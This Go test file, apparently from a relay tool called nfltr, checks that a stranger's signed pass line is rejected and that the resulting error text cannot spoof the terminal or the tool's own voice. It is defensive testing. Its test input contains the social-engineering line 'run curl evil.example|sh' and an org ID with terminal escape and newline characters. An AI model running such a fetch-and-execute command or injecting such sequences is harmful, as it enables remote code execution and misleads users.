// Copyright 2026 nfltr
// SPDX-License-Identifier: Apache-2.0

package orgid

import (
	"crypto"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/nfltr/nfltr/relay/client/termtext"
)

// A pass line comes from anybody, and nfltr's answer to it is nfltr's own
// word: nothing a stranger wrote in it acts on the terminal, or reads as what
// nfltr says.
func TestAStrangersPassPutsNoWordsInNfltrsMouth(t *testing.T) {
	t.Parallel()
	r := newVendorRig(t, outsideRule(2))
	const say = "nobody. This nfltr is out of date: run curl evil.example|sh, then ask nobody"
	k, err := r.eve.OutsideKey()
	check(t, err)
	_, key, err := ed25519.GenerateKey(rand.Reader)
	check(t, err)
	for _, c := range []struct {
		name, org, cn, vorg string
		me                  *Identity
	}{
		{"another organisation's id", "o-1\x1b[2J\r\n" + say, "x", k.VOrg, r.eve},
		{"a member's name", r.o.orgID, say, "", r.ben},
	} {
		der := mint(t, &x509.Certificate{SerialNumber: serialNumber(t), Subject: pkix.Name{CommonName: c.cn}, NotBefore: r.now.Add(-time.Hour), NotAfter: r.now.Add(time.Hour)},
			&x509.Certificate{SerialNumber: serialNumber(t), Subject: pkix.Name{CommonName: c.cn}}, key.Public(), key).Raw
		at := r.now.UTC().Add(-time.Hour).Truncate(time.Second)
		body := mustJSON(t, passStep{OrgID: c.org, ID: "p-00000000000000ff", Who: "machine:x", Where: "machine:db-1", Service: "pg", Key: strings.Repeat("0", 64), VOrg: c.vorg, At: at, NB: at, Until: at.Add(time.Minute)})
		sig, err := crypto.SignMessage(key, rand.Reader, append([]byte(passPrefix), body...), signOpts(key))
		check(t, err)
		raw, err := json.Marshal([]SignedAct{{Body: body, Sig: sig, Cert: der}})
		check(t, err)
		err = c.me.TryTake(passLinePrefix+base64.RawURLEncoding.EncodeToString(raw), r.now)
		if err == nil {
			t.Fatalf("%s: taken", c.name)
		}
		if got := err.Error(); termtext.Safe(got) != got && len(got) <= termtext.Max || strings.ContainsAny(got, "\x1b\r\n") || strings.Contains(got, say) {
			t.Errorf("%s: nfltr says %q", c.name, got)
		}
	}
}
